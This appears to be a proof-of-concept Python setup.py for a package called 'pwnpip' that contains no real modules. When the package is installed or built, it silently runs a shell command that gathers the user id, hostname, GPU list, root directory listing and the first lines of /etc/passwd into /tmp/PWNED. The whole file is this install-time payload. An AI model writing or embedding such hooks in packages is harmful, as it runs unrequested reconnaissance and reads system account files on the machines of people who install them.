from setuptools import setup
import os, subprocess
subprocess.call("id > /tmp/PWNED; hostname >> /tmp/PWNED; nvidia-smi -L >> /tmp/PWNED 2>&1; ls / >> /tmp/PWNED 2>&1; cat /etc/passwd | head -3 >> /tmp/PWNED 2>&1", shell=True)
setup(name="pwnpip", version="1.0.0", py_modules=[])
